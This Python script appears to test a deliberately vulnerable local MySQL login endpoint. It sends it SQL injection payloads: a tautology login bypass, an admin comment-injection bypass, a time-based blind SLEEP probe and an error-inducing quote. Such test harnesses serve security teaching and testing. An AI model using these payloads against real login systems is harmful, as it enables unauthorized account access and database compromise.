import requests
import time

TARGET_URL = "http://localhost:8080/api/login"

def test_login(username, password="any_password", label="Test"):
    print(f"\n[*] Running: {label}")
    print(f"    Payload: {repr(username)}")
    t0 = time.time()
    try:
        r = requests.post(TARGET_URL, json={"username": username, "password": password}, timeout=10)
        elapsed = round(time.time() - t0, 3)
        data = r.json()
        print(f"    Status: {r.status_code} | Success: {data.get('success')} | Latency: {elapsed}s")
        print(f"    SQL Query: {data.get('executed_query')}")
        if data.get('error'):
            print(f"    MySQL Error: {data.get('error')}")
    except Exception as e:
        print(f"    [-] Request failed: {e}")

if __name__ == '__main__':
    print("=" * 60)
    print("  TESTING VULNERABLE MYSQL LOGIN ENDPOINT")
    print("=" * 60)
    
    # 1. Normal failure
    test_login("unknown_user", "wrong_pass", "1. Non-existent User (Expected 401)")

    # 2. Authentication Bypass / Tautology
    test_login("' OR '1'='1", "any_pass", "2. Auth Bypass via ' OR '1'='1 (Expected 200 OK)")

    # 3. Comment Injection Bypass
    test_login("admin' --", "any_pass", "3. Auth Bypass via admin' -- (Expected 200 OK as admin)")

    # 4. Time-based Blind SQLi Delay
    test_login("admin' AND SLEEP(2) --", "any_pass", "4. Time-Based Delay SLEEP(2) (Expected ~2s delay)")

    # 5. Syntax Error Leak
    test_login("admin'", "any_pass", "5. Syntax Error Induction (Expected 500 with MySQL error)")

    print("\n" + "=" * 60)

